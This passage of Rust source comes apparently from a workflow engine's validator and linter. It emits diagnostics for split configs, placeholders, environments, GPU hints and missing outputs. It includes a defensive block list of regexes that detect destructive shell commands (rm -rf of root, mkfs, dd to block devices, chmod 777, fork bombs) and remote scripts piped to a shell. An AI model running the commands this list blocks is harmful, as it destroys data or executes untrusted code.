                         by = \"chr\") and reference it as {chr} in transform.map"
                            .to_string(),
                    ),
                    coercion_rule: None,
                });
            }
            // Source checks follow the documented priority
            // `values > values_from > n > glob`: a lower-priority source is
            // dead config when a higher one is declared, so validating it
            // would disagree with the expansion path (which simply never
            // reads it).
            if split.values.is_empty() {
                if let Some(values_from) = &split.values_from {
                    // A values_from reference that RESOLVES to an empty
                    // list is statically empty. An unresolvable key may
                    // still be supplied by `--arg` or a parent include, so
                    // only expansion rejects it.
                    if let Some(values) = config.resolve_config_list(values_from)
                        && values.is_empty()
                    {
                        diagnostics.push(Diagnostic {
                            severity: Severity::Error,
                            message: format!(
                                "transform rule '{}' split.values_from '{}' resolved to no \
                                 values — the transform would expand to zero map instances",
                                rule.name, values_from
                            ),
                            rule: Some(rule.name.clone()),
                            code: "E023".to_string(),
                            suggestion: Some(
                                "define the config key as a non-empty array or comma list, \
                                 or use split.values/split.n instead"
                                    .to_string(),
                            ),
                            coercion_rule: None,
                        });
                    }
                } else if let Some(n_str) = &split.n {
                    if let crate::config::SplitNResolution::Invalid { reason } =
                        config.classify_split_n(n_str)
                    {
                        diagnostics.push(Diagnostic {
                            severity: Severity::Error,
                            message: format!(
                                "transform rule '{}' split.n '{}' {}",
                                rule.name, n_str, reason
                            ),
                            rule: Some(rule.name.clone()),
                            code: "E023".to_string(),
                            suggestion: Some(
                                "use a positive integer within the instance cap, or provide \
                                 split.values/split.values_from"
                                    .to_string(),
                            ),
                            coercion_rule: None,
                        });
                    }
                } else if split.glob.is_none() {
                    diagnostics.push(Diagnostic {
                        severity: Severity::Error,
                        message: format!(
                            "transform rule '{}' has no split values — declare split.values, \
                             split.values_from, split.n, or split.glob",
                            rule.name
                        ),
                        rule: Some(rule.name.clone()),
                        code: "E023".to_string(),
                        suggestion: Some(
                            "provide values, values_from, n, or glob in split config".to_string(),
                        ),
                        coercion_rule: None,
                    });
                }
            }
        }
    }
    // An empty declared sample group fans out to zero (group, sample)
    // combinations. It is always author error — data-driven groups come
    // from `sample_pattern`/`sample_groups_file`, both of which are fully
    // loaded before validation.
    for group in &config.sample_groups {
        if group.samples.is_empty() {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "sample group '{}' has no samples — a run that binds {{sample}}/{{group}} \
                     to this group will fail closed unless samples are supplied at run time",
                    group.name
                ),
                rule: None,
                code: "W042".to_string(),
                suggestion: Some(
                    "list at least one sample, remove the group, or supply the cohort at \
                     run time with `--samples @sheet.tsv` (validate has no data to judge); \
                     dry-run/run still fail closed when no domain binds"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }
    }

    let valid = !diagnostics.iter().any(|d| d.severity == Severity::Error);

    ValidationResult {
        valid,
        diagnostics,
        format_version: FORMAT_VERSION.to_string(),
    }
}

/// Blocking shell patterns shared by lint (E011) and the dry-run preview
/// (issue #142 LOW) — a blocked command must never be previewed as "would
/// execute".
static BLOCKING_PATTERNS: LazyLock<Vec<(Regex, &str, &str)>> = LazyLock::new(|| {
    let patterns: &[(&str, &str, &str)] = &[
        (
            r"rm\s+-rf\s+(?:--\S+\s+)*[/~]",
            "RECURSIVE_DELETION",
            "dangerous recursive deletion of root/home",
        ),
        (
            r"rm\s+-r\s+(?:--\S+\s+)*/",
            "RECURSIVE_DELETION",
            "recursive deletion of root without force flag",
        ),
        (
            r"mkfs\.?\w*",
            "FILESYSTEM_DESTRUCTION",
            "filesystem creation command",
        ),
        (r"mkswap", "FILESYSTEM_DESTRUCTION", "swap creation command"),
        (
            r"dd\s+if=.*of=/dev/sd",
            "FILESYSTEM_DESTRUCTION",
            "dd write to block device",
        ),
        (
            r"dd\s+if=/dev/(?:zero|random|urandom)",
            "DATA_DESTRUCTION",
            "data destruction via dd from /dev",
        ),
        (
            r"chmod\s+.*777\s+/",
            "PERMISSION_ESCALATION",
            "world-writable root permission",
        ),
        (
            r"chmod\s+-R\s+777",
            "PERMISSION_ESCALATION",
            "recursive world-writable permission",
        ),
        (
            r">\s*/dev/sd[a-z]",
            "BLOCK_DEVICE_WRITE",
            "redirect to block device",
        ),
        (
            r">>\s*/dev/sd[a-z]",
            "BLOCK_DEVICE_WRITE",
            "append to block device",
        ),
        (
            r"(?:wget|curl).*\|\s*(?:sh|bash|dash)",
            "REMOTE_EXECUTION",
            "remote script piped to shell",
        ),
        (r"\(\)\s*\{.*:.*\|.*&.*\}", "FORK_BOMB", "fork bomb pattern"),
        (r":\(\)\s*\{", "FORK_BOMB", "fork bomb variant"),
    ];
    patterns
        .iter()
        .filter_map(|(re, name, desc)| Regex::new(re).ok().map(|r| (r, *name, *desc)))
        .collect()
});

/// Whether `shell` matches a blocking (E011) pattern, returning the
/// category and description of the first match.
pub fn shell_blocking_pattern(shell: &str) -> Option<(&'static str, &'static str)> {
    BLOCKING_PATTERNS
        .iter()
        .find_map(|(re, category, description)| {
            re.is_match(shell).then_some((*category, *description))
        })
}

/// W034 (issue #830): `{input[N]}` / `{output[N]}` and named
/// `{input.key}` / `{output.key}` references the rule's declared
/// patterns cannot satisfy.
///
/// `render_shell_command_inner` substitutes the indexed form only for
/// `i < len()` — map inputs iterate their keys in sorted order, `Dir`
/// exposes exactly one entry — and the named form only for keys the map
/// actually declares. An out-of-range index or unknown key survives
/// rendering as literal brace text, so the tool is invoked with a
/// argument like `{input[9]}` and fails with an unrelated "No such file
/// or directory" even though the intended file visibly exists in the
/// pattern list. Comments are prose, not executed code, so they are
/// stripped before scanning (same rule as the runtime residual guard).
/// Script *paths* go through the same renderer as shell commands, so
/// both texts are scanned; one diagnostic is emitted per distinct
/// offending placeholder.
fn lint_io_placeholder_range(rule: &Rule) -> Vec<Diagnostic> {
    let mut diagnostics = Vec::new();
    let mut flagged_indexed: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
    let mut flagged_named: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
    let cmd_texts = rule
        .shell
        .iter()
        .chain(rule.script.iter())
        .map(|text| crate::wildcard::strip_shell_comments(text));
    for text in cmd_texts {
        for cap in IO_INDEXED_PLACEHOLDER_RE.captures_iter(&text) {
            let token = cap[0].to_string();
            if !flagged_indexed.insert(token.clone()) {
                continue;
            }
            let index: usize = cap[2].parse().unwrap_or(usize::MAX);
            let (patterns, noun) = split_io_family(rule, &cap[1]);
            if index >= patterns.len() {
                let keys = sorted_io_keys(patterns);
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!(
                        "`{token}` is out of range: the rule declares only {}, so the \
                         placeholder is never substituted and the tool receives literal brace text",
                        crate::plural(patterns.len(), noun, &format!("{noun}s"))
                    ),
                    rule: Some(rule.name.clone()),
                    code: "W034".to_string(),
                    suggestion: Some(if let Some(keys) = keys {
                        format!(
                            "map-form {noun}s index their keys in sorted order ({keys}) — valid \
                             indices are 0..{}, and `{noun}.<key>` named access is preferred",
                            patterns.len()
                        )
                    } else {
                        format!(
                            "use an index in 0..{}, or `{{{noun}}}` to interpolate all {noun}s; \
                             for role-bearing {noun}s prefer map-form named access \
                             (`{noun}.<key> = \"...\"` + `{{{noun}}}.<key>`) so references \
                             survive reordering",
                            patterns.len()
                        )
                    }),
                    coercion_rule: None,
                });
            }
        }
        for cap in IO_NAMED_PLACEHOLDER_RE.captures_iter(&text) {
            let token = cap[0].to_string();
            if !flagged_named.insert(token.clone()) {
                continue;
            }
            let (patterns, noun) = split_io_family(rule, &cap[1]);
            let declared = match patterns {
                crate::rule::FilePatterns::Map(map) => map.contains_key(&cap[2]),
                _ => false,
            };
            if !declared {
                let keys = sorted_io_keys(patterns);
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!(
                        "`{token}` does not match any declared {noun}: the placeholder is never \
                         substituted and the tool receives literal brace text"
                    ),
                    rule: Some(rule.name.clone()),
                    code: "W034".to_string(),
                    suggestion: Some(if let Some(keys) = keys {
                        format!("this rule's {noun} keys are: {keys}")
                    } else {
                        format!(
                            "named access requires a map-form {noun} (`{noun}.<key> = \"...\"`); \
                             this rule declares a list — use `{{{noun}}}` or an in-range \
                             `{{{noun}[N]}}`"
                        )
                    }),
                    coercion_rule: None,
                });
            }
        }
    }
    diagnostics
}

/// Resolve a captured `input`/`output` family name to that side's
/// declared patterns.
fn split_io_family<'a>(
    rule: &'a Rule,
    family: &str,
) -> (&'a crate::rule::FilePatterns, &'static str) {
    if family == "input" {
        (&rule.input, "input")
    } else {
        (&rule.output, "output")
    }
}

/// Sorted key list for map-form patterns (`None` for list/dir forms) —
/// the same order `FilePatterns::get_index` iterates.
fn sorted_io_keys(patterns: &crate::rule::FilePatterns) -> Option<String> {
    match patterns {
        crate::rule::FilePatterns::Map(map) => {
            let mut keys: Vec<&String> = map.keys().collect();
            keys.sort();
            Some(
                keys.into_iter()
                    .map(|k| k.as_str())
                    .collect::<Vec<_>>()
                    .join(", "),
            )
        }
        _ => None,
    }
}

/// Dotted placeholder namespaces the engine actually substitutes (or
/// statically validates) — anything else in a `{namespace.key}` brace
/// group renders as literal brace text. `input`/`output` are recognized
/// but their key mistakes have the stricter W034 checks; `input_group` is
/// the `input_groups` capture vocabulary (docs: `{input_group.lane}`).
const RECOGNIZED_PLACEHOLDER_NAMESPACES: [&str; 8] = [
    "config",
    "params",
    "wildcard",
    "meta",
    "values",
    "input",
    "output",
    "input_group",
];

/// W039 (issue #142 H1 parity): dotted `{namespace.key}` references whose
/// namespace the engine does not recognize. Bare `{token}` wildcards get a
/// runtime unknown-wildcard warning and `input`/`output` mistakes have
/// W034, but an unrecognized *dotted* namespace (a `{metadata.batch}` typo
/// for `{meta.batch}`) falls through every guard — the runtime residual
/// scan's substring checks (`{config.`, `{meta.`, …) only match the
/// namespaces it knows — so the token renders literally and the tool
/// fails on input that looks valid. Scan shell/script text (comments
/// stripped, same rule as the runtime guard) for dotted tokens whose
/// namespace is unrecognized, with a did-you-mean hint for
/// prefix-extended/truncated typos.
fn lint_dotted_placeholders(rule: &Rule) -> Vec<Diagnostic> {
    let mut diagnostics = Vec::new();
    let mut flagged: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
    let namespace_list = RECOGNIZED_PLACEHOLDER_NAMESPACES
        .iter()
        .map(|n| format!("{{{}.<key>}}", n))
        .collect::<Vec<_>>()
        .join(", ");
    let cmd_texts = rule
        .shell
        .iter()
        .chain(rule.script.iter())
        .map(|text| crate::wildcard::strip_shell_comments(text));
    for text in cmd_texts {
        for cap in DOTTED_PLACEHOLDER_RE.captures_iter(&text) {
            let token = cap[0].to_string();
            if !flagged.insert(token.clone()) {
                continue;
            }
            let namespace = &cap[1];
            if RECOGNIZED_PLACEHOLDER_NAMESPACES.contains(&namespace) {
                continue;
            }
            // Did-you-mean: prefix-extended typos (`metadata` → `meta`)
            // and truncated ones (`conf` → `config`) are the realistic
            // mistake shapes.
            let hint = RECOGNIZED_PLACEHOLDER_NAMESPACES
                .iter()
                .find(|name| namespace.starts_with(*name) || name.starts_with(namespace))
                .map(|name| format!("did you mean `{{{name}.{}}}`?", &cap[2]));
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "`{token}` uses an unrecognized placeholder namespace — the token is \
                     never substituted and the tool receives literal brace text"
                ),
                rule: Some(rule.name.clone()),
                code: "W039".to_string(),
                suggestion: Some(match hint {
                    Some(hint) => format!("{hint} Recognized namespaces are: {namespace_list}."),
                    None => format!("recognized namespaces are: {namespace_list}."),
                }),
                coercion_rule: None,
            });
        }
    }
    diagnostics
}

/// W041 (issue #1078 F1): a rule references a sample-domain token
/// (`{sample}`, `{group}`, `{wildcard.sample}`, `{wildcard.group}`,
/// `{meta.<column>}`) with no binding source, so the rule runs once and
/// the token stays unbound — the execution-time gate rejects it before the
/// shell spawns. The binding model is shared with `expand_wildcards`
/// (`WorkflowConfig::unbound_sample_domain_tokens`), so a
/// `sample_pattern`/`pairs_pattern` declaration counts even when lint runs
/// without the data mounted (H4), a scatter binds its variable, and
/// `singleton = true` suppresses only `{meta.*}` — a `{sample}` survivor
/// is always a defect (M4).
fn lint_unbound_sample_domain(rule: &Rule, config: &WorkflowConfig) -> Vec<Diagnostic> {
    let unbound = config.unbound_sample_domain_tokens(rule);
    if unbound.is_empty() {
        return Vec::new();
    }
    let list = unbound.into_iter().collect::<Vec<_>>().join(", ");
    vec![Diagnostic {
        severity: Severity::Warning,
        message: format!(
            "the rule references {list} with no binding source — it runs once \
             and the token(s) stay unbound (the execution-time placeholder gate \
             rejects the rendered command)"
        ),
        rule: Some(rule.name.clone()),
        code: "W041".to_string(),
        suggestion: Some(
            "bind the sample domain in input/output (for example `{sample}`) or in a \
             `{meta.<column>}` OUTPUT path, and declare its source \
             (`[[sample_groups]]`, `[[pairs]]`, `sample_pattern`, `pairs_pattern`, \
             `[[values]]`, or a scatter); for a deliberate one-instance `{meta.*}` \
             read declare `singleton = true`"
                .to_string(),
        ),
        coercion_rule: None,
    }]
}

/// Perform best-practice linting on a workflow configuration.
///
/// Checks for:
/// - Missing descriptions on rules
/// - Unused rules (no dependents and not a target)
/// - Naming convention violations
/// - Missing log files for complex rules
/// - Suboptimal resource allocations
pub fn lint_format(
    config: &WorkflowConfig,
    script_base: Option<&std::path::Path>,
) -> Vec<Diagnostic> {
    let mut diagnostics = Vec::new();

    // W001: Missing workflow description
    if config.workflow.description.is_none() {
        diagnostics.push(Diagnostic {
            severity: Severity::Warning,
            message: "workflow has no description".to_string(),
            rule: None,
            code: "W001".to_string(),
            suggestion: Some("add description = \"...\" to the [workflow] section".to_string()),
            coercion_rule: None,
        });
    }

    // W002: Missing workflow author
    if config.workflow.author.is_none() {
        diagnostics.push(Diagnostic {
            severity: Severity::Warning,
            message: "workflow has no author".to_string(),
            rule: None,
            code: "W002".to_string(),
            suggestion: Some("add author = \"...\" to the [workflow] section".to_string()),
            coercion_rule: None,
        });
    }

    // Build DAG for dependency analysis — with config values, so
    // config-routed edges count for leaf/dependent lints (W007/W019) the
    // same way they exist at run time (issue #466).
    let dag =
        WorkflowDag::from_rules_with_config(&config.rules, &config.config_placeholder_values())
            .ok();

    // Wildcard sources the engine can actually expand (W024): the same
    // declaration model W041 uses (`declared_fanout_wildcards`), including
    // `sample_pattern`/`pairs_pattern` declarations even when the data is
    // not mounted — anything else referenced as `{name}` stays LITERAL at
    // run time.
    let declared_wildcards = config.declared_fanout_wildcards();
    // Engine placeholders substituted at execution time (process.rs) —
    // always available, never literal.
    const ENGINE_PLACEHOLDERS: [&str; 8] = [
        "input",
        "output",
        "log",
        "threads",
        "memory",
        "effective_threads",
        "effective_memory_mb",
        // Injected by the transform/combine expansion.
        "chunks",
    ];

    // W045 (issue #1486 E2): config values `{config.*}` in a declared script
    // path expand before the existence check, the same values the executor
    // bakes into the path at run time.
    let script_vars = config.config_placeholder_values();

    for rule in &config.rules {
        // W003: Missing rule description
        if rule.description.is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: "rule has no description".to_string(),
                rule: Some(rule.name.clone()),
                code: "W003".to_string(),
                suggestion: Some(format!(
                    "add description = \"Brief one-line description of what {} does\" to this rule",
                    rule.name
                )),
                coercion_rule: None,
            });
        }

        // W040 (issue #1040): the lint mirror of E022 — the rule has no
        // non-empty shell and no script, so the engine will skip it at run
        // time ("no shell or script defined"). Transform rules are exempt
        // for the same reason as in E022.
        let has_non_empty_shell = rule
            .shell
            .as_deref()
            .is_some_and(|shell| !shell.trim().is_empty());
        let has_non_empty_script = rule
            .script
            .as_deref()
            .is_some_and(|script| !script.trim().is_empty());
        if !has_non_empty_shell && !has_non_empty_script && rule.transform.is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message:
                    "rule has no runnable command — shell is missing or empty and no script is declared; the rule is skipped at run time"
                        .to_string(),
                rule: Some(rule.name.clone()),
                code: "W040".to_string(),
                suggestion: Some(
                    "add a non-empty shell or script — `validate` reports the same condition as E022"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W004: Missing log file for rules with shell commands.
        // Info, not Warning (issue #375 D5): the engine always captures
        // stdout/stderr into job records regardless of `log`, and the
        // `{log}` placeholder is wired — so this is advisory polish, and
        // as a Warning it was 161 of the 240 lint findings on a
        // 27-rule pipeline port.
        if rule.shell.is_some() && rule.log.is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: "rule has a shell command but no log file specified".to_string(),
                rule: Some(rule.name.clone()),
                code: "W004".to_string(),
                suggestion: Some(format!("add log = \"logs/{}.log\"", rule.name)),
                coercion_rule: None,
            });
        }

        // W005: High thread count without memory specification
        if rule.effective_threads() > 8 && rule.effective_memory().is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: "rule uses >8 threads but has no memory specification".to_string(),
                rule: Some(rule.name.clone()),
                code: "W005".to_string(),
                suggestion: Some(
                    "add memory = \"32G\" or appropriate memory specification".to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W025: Deprecated rule-level threads/memory keys (issue #142 M12).
        // `threads`/`memory` at rule level were superseded by
        // `resources.threads`/`resources.memory` in v0.4 and are never
        // flagged — a deprecated key that silently passes lint invites
        // new workflows to keep using it.
        if rule.threads.is_some() || rule.memory.is_some() {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: "rule uses deprecated rule-level threads/memory — move them under \
                          [rules.resources]"
                    .to_string(),
                rule: Some(rule.name.clone()),
                code: "W025".to_string(),
                suggestion: Some(
                    "replace `threads = N` / `memory = \"8G\"` with \
                     `resources.threads = N` / `resources.memory = \"8G\"` under this rule"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W034 (issue #830): input/output placeholders referencing an
        // index or named key the rule does not declare — statically
        // decidable, always a bug (the placeholder renders as literal
        // brace text and the tool fails on a path that looks valid).
        diagnostics.extend(lint_io_placeholder_range(rule));

        // W039 (issue #142 H1 parity): dotted `{namespace.key}` tokens whose
        // namespace the engine does not recognize — like W034, statically
        // decidable and always a bug (the token renders as literal brace
        // text); the bare-token and [[values]] analogs already warn.
        diagnostics.extend(lint_dotted_placeholders(rule));

        // W041 (issue #1078 F1): sample-domain placeholders with no
        // fan-out trigger field binding them run once with unbound tokens.
        diagnostics.extend(lint_unbound_sample_domain(rule, config));

        // W006: Naming convention (should use snake_case)
        if rule.name.contains('-') {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: "consider using snake_case (underscores) instead of hyphens in rule names"
                    .to_string(),
                rule: Some(rule.name.clone()),
                code: "W006".to_string(),
                suggestion: Some(format!("rename to \"{}\"", rule.name.replace('-', "_"))),
                coercion_rule: None,
            });
        }

        // W007: Leaf rule without target flag
        if let Some(ref dag) = dag
            && let Ok(dependents) = dag.dependents(&rule.name)
            && dependents.is_empty()
            && !rule.target
            && !rule.output.is_empty()
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: "leaf rule (no dependents) could be marked as target = true".to_string(),
                rule: Some(rule.name.clone()),
                code: "W007".to_string(),
                suggestion: Some("add target = true to this rule".to_string()),
                coercion_rule: None,
            });
        }

        // A rule is executable when it has a shell, a script, or a transform
        // pipeline; W008/W019 and friends share this predicate.
        let executes = rule.shell.is_some() || rule.script.is_some() || rule.transform.is_some();

        // W008: No environment resolvable anywhere. Must mirror
        // WorkflowConfig::resolve_environment (config/expand.rs) — env_group →
        // rule.environment → defaults.environment — or the lint fires on rules
        // that actually inherit a real environment at run time (live: a
        // workflow with only [defaults] environment saw every rule told
        // "will use system environment" while dry-run applied conda).
        // Script- and transform-backed rules run in the same bare system
        // shell as a `shell =` rule (issue #1486 C1), so they are included.
        if executes && config.resolve_environment(rule).is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: "rule has no environment specification; will use system environment"
                    .to_string(),
                rule: Some(rule.name.clone()),
                code: "W008".to_string(),
                suggestion: Some(
                    "declare an environment for this rule via [rules.<name>.environment] (conda, docker, pixi, …), or a shared [defaults.environment]"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W043 (issue #1220): a rule selects an `[env_groups.<g>]` that is
        // empty. `resolve_environment` returns `Some(empty spec)`, so W008
        // above stays silent (the rule is not un-resolvable) yet the group
        // contributes nothing and the rule silently runs in `system` — the
        // group name reads as if it isolates an environment while the shell
        // gets the bare host. Statically decidable: an empty group is always
        // author error, so warn once per selecting rule.
        if let Some(group_name) = rule.env_group.as_deref()
            && let Some(group) = config.env_groups.get(group_name)
            && group.is_empty()
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "rule selects env_group '{group_name}', but [env_groups.{group_name}] \
                     is empty — the rule will silently run in the system environment"
                ),
                rule: Some(rule.name.clone()),
                code: "W043".to_string(),
                suggestion: Some(format!(
                    "populate [env_groups.{group_name}] with a backend (conda/mamba/pixi/\
                     docker/singularity/venv/modules) or remove env_group from rule '{}'",
                    rule.name
                )),
                coercion_rule: None,
            });
        }

        // W044 (issue #1486 D1): `resources.gpu` / `resources.gpu_spec` drive
        // cluster scheduler directives and container-image selection, but a
        // default local run has no GPU capacity — the declaration is metadata
        // there and never gates dispatch (three `gpu = 1` rules run
        // concurrently). Advisory (Info), not Warning: the declaration is
        // legitimate for cluster-targeted workflows, so `lint --strict` must
        // not fail them. Local enforcement is opt-in: `--max-gpus N` /
        // `OXO_FLOW_MAX_GPUS` (capacity-level, issue #1486 D1) or a
        // `[resource_groups]` pool consumed through `resources.groups`; the
        // same predicate drives the local-executor run-time warning.
        let requested_gpus = rule.resources.requested_gpu_count();
        if requested_gpus > 0 {
            diagnostics.push(Diagnostic {
                severity: Severity::Info,
                message: format!(
                    "rule declares a GPU requirement ({requested_gpus} GPU(s)) but GPU is not \
                     a local scheduling constraint by default — the local executor treats it as \
                     metadata and does not serialize GPU rules or gate dispatch unless the run \
                     sets a local GPU capacity with --max-gpus / OXO_FLOW_MAX_GPUS"
                ),
                rule: Some(rule.name.clone()),
                code: "W044".to_string(),
                suggestion: Some(
                    "for local enforcement pass --max-gpus N (or set OXO_FLOW_MAX_GPUS=N), or \
                     declare [resource_groups.<pool>] max = <n> and consume it via \
                     resources.groups = { <pool> = <n> }; cluster mapping is \
                     per backend — SLURM/PBS/SGE prefer resources.gpu_spec when present, LSF \
                     reads resources.gpu only, Kubernetes/AWS Batch prefer resources.gpu, and \
                     GCP Batch/Tencent Batch do not map GPU (see the execution-backends GPU \
                     mapping)"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W019: Rule executes a command but declares no outputs. The engine's
        // correctness machinery is output-driven — freshness checks, dataflow
        // edges, failure invalidation (issue #118) — so an empty output list
        // means downstream rules can only order against this rule via an
        // explicit depends_on, and the produced files are invisible to the
        // planner (live: auto-sra's dumps declared output = [] while writing
        // the FASTQs merges consume — the missing edges fed a priority
        // starvation incident).
        //
        // Skipped when the rule has dependents — they already order against
        // it via depends_on (the only possible edge for an output-less
        // rule), so the old suggestion ("add depends_on to every consumer")
        // could never silence the warning — and when `when = "false"`: the
        // rule can never execute, so its missing outputs are moot (mirrors
        // the engine's evaluate_condition literal handling). Transform rules
        // are included — `transform.map` executes even though the rule
        // declares no outputs of its own.
        // "Can never run" is a gate verdict, not a literal-string match
        // (#739): a gate that evaluates false under the current [config]
        // means the rule never executes and W019/W024's run-time
        // consequences are moot — the same call the input-existence gate
        // above makes (#493). Conditions referencing wildcards or
        // `{meta.*}` columns bake per instance and stay conservatively
        // checkable here, matching deep_check's raw-config guard.
        let can_never_run = rule.when.as_deref().is_some_and(|when| {
            !when.contains('{')
                && !crate::executor::process::evaluate_condition_with_wildcards_and_base_dir(
                    when,
                    &config.config,
                    &std::collections::HashMap::new(),
                    config.base_dir(),
                )
        });
        let has_dependents = dag
            .as_ref()
            .and_then(|d| d.dependents(&rule.name).ok())
            .is_some_and(|deps| !deps.is_empty());
        if rule.output.is_empty() && executes && !can_never_run && !has_dependents {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: "rule executes a command but declares no outputs".to_string(),
                rule: Some(rule.name.clone()),
                code: "W019".to_string(),
                suggestion: Some(
                    "declare output = [...] naming the files this rule produces, or add a depends_on entry for this rule to each rule that consumes its files".to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W045 (issue #1486 E2): the lint mirror of E025 — a `script =` file
        // that does not exist deterministically fails the rule at execution
        // (`python: can't open file`), yet the workflow validated green.
        // The shared resolver decides which file an interpreter-led
        // declaration executes; a dynamic token (`$PWD/…`, `~/…`, a
        // wildcard) or an interpreter-less form is skipped rather than
        // guessed at. Warning here (validate reports the hard error E025)
        // for the same reason W040 mirrors E022: lint stays advisory.
        if let (Some(base), Some(_script)) = (script_base, rule.script.as_deref())
            && !can_never_run
            && !config.scatter_fan_out_is_empty(rule)
            && let Some((declared, resolved)) =
                crate::deep_check::missing_script_file(rule, &script_vars, base)
        {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "script file '{declared}' declared by rule '{}' does not exist — the rule fails at execution",
                    rule.name
                ),
                rule: Some(rule.name.clone()),
                code: "W045".to_string(),
                suggestion: Some(format!(
                    "create {} (resolved relative to the workflow directory) or correct the rule's `script` path — `validate` reports the same condition as E025",
                    resolved.display()
                )),
                coercion_rule: None,
            });
        }

        // W035: Shell glob reads outside declared inputs. A glob in a
        // command (`cat stats/*.count.txt`) is expanded by the shell at run
        // time — the DAG builder never sees it, so a rule that declares no
        // inputs gets no edges against the rules that create those files and
        // can be scheduled before them (the command then fails with e.g.
        // `cat: 'stats/*.count.txt': No such file or directory`). Glob
        // inputs declared in `input` are different: the DAG builder
        // compiles them and links every matching producer output.
        if rule.input.is_empty()
            && rule.expand_inputs.is_empty()
            && rule.input_groups.is_empty()
            && rule.input_function.is_none()
            && executes
            && !can_never_run
        {
            let mut glob_reads: std::collections::BTreeSet<String> = Default::default();
            let cmd_texts = rule
                .shell
                .iter()
                .chain(rule.script.iter())
                .map(|text| crate::wildcard::strip_shell_comments(text));
            for text in cmd_texts {
                for line in text.lines() {
                    let mut prev = "";
                    for word in line.split_whitespace() {
                        let token = word
                            .trim_matches(|c| c == '"' || c == '\'')
                            .trim_end_matches([';', ',', ')']);
                        if token.contains('/')
                            && !word.starts_with('-')
                            && !prev.starts_with('-')
                            && prev != "rm"
                            && (token.contains('*') || token.contains('?') || token.contains('['))
                        {
                            glob_reads.insert(token.to_string());
                        }
                        prev = word;
                    }
                }
            }
            for token in glob_reads {
                diagnostics.push(Diagnostic {
                    severity: Severity::Warning,
                    message: format!(
                        "command reads glob `{token}` but the rule declares no inputs — shell globs create no DAG dependency, so this rule may run before the files it reads exist"
                    ),
                    rule: Some(rule.name.clone()),
                    code: "W035".to_string(),
                    suggestion: Some(
                        "declare the glob in `input = [...]` (glob inputs are matched against producer outputs and create real DAG edges), or list the files via `expand_inputs` for gather steps"
                            .to_string(),
                    ),
                    coercion_rule: None,
                });
            }
        }

        // W036: `input_function` declared but never called. The field is
        // parsed, round-tripped, and impact-tracked, but no dynamic input
        // resolution exists — its only effect today is to suppress W035
        // above, which reads as if the engine would fill the input list at
        // run time. It never does, so a workflow author relying on it gets
        // neither edges nor inputs (issue #1013 E3). Fires alongside the
        // W035 suppression rather than instead of it: the glob read is
        // still real even though the nominal escape hatch is not.
        if rule.input_function.is_some() && executes && !can_never_run {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "input_function `{}` is parsed but no dynamic input resolution is performed by the engine — the input list will stay as declared",
                    rule.input_function.as_deref().unwrap_or_default()
                ),
                rule: Some(rule.name.clone()),
                code: "W036".to_string(),
                suggestion: Some(
                    "declare the inputs statically (`input = [...]`, glob inputs, or `expand_inputs`) — dynamic input functions are not supported yet"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W037: `resource_hint.runtime` / `resource_hint.io_bound` are
        // parsed and round-tripped but consumed by nothing — the memory
        // estimator reads only `input_size` and `memory_scale`. A workflow
        // author setting them expects scheduler behavior that does not
        // exist; naming the reserved knobs at lint time keeps the gap
        // visible (issue #1013 E7).
        if let Some(hint) = &rule.resource_hint
            && (hint.runtime.is_some() || hint.io_bound.is_some())
            && executes
            && !can_never_run
        {
            let fields = match (hint.runtime.is_some(), hint.io_bound.is_some()) {
                (true, true) => "runtime and io_bound",
                (true, false) => "runtime",
                _ => "io_bound",
            };
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: format!(
                    "resource_hint {fields} parsed but not consumed — the scheduler only uses input_size and memory_scale today"
                ),
                rule: Some(rule.name.clone()),
                code: "W037".to_string(),
                suggestion: Some(
                    "declare enforced limits instead (resources.time_limit, resources.memory, resources.threads) — runtime and io_bound are reserved for future scheduler work"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W038: `format_hint` is parsed and round-tripped but consumed by
        // nothing — no I/O optimization or validation reads it. An author
        // setting it expects behavior that does not exist; naming the
        // reserved knob at lint time keeps the gap visible (issue #1013
        // E4). `pipe` is NOT flagged: since #997 it selects
        // `staging_mode = "stream_fifo"` by default for remote inputs.
        let has_format_hint = !rule.format_hint.is_empty();
        if has_format_hint && executes && !can_never_run {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message:
                    "format_hint parsed but not consumed — the engine performs no format-specific I/O today"
                        .to_string(),
                rule: Some(rule.name.clone()),
                code: "W038".to_string(),
                suggestion: Some(
                    "remove the directive, or rely on staging_mode = \"stream_fifo\" for real FIFO staging — format_hint is reserved for future I/O work"
                        .to_string(),
                ),
                coercion_rule: None,
            });
        }

        // W009: Very high thread count (>32) without memory specification
        if rule.effective_threads() > 32 && rule.effective_memory().is_none() {
            diagnostics.push(Diagnostic {
                severity: Severity::Warning,
                message: "rule uses >32 threads but has no memory specification — high-thread jobs typically need significant memory".to_string(),
                rule: Some(rule.name.clone()),
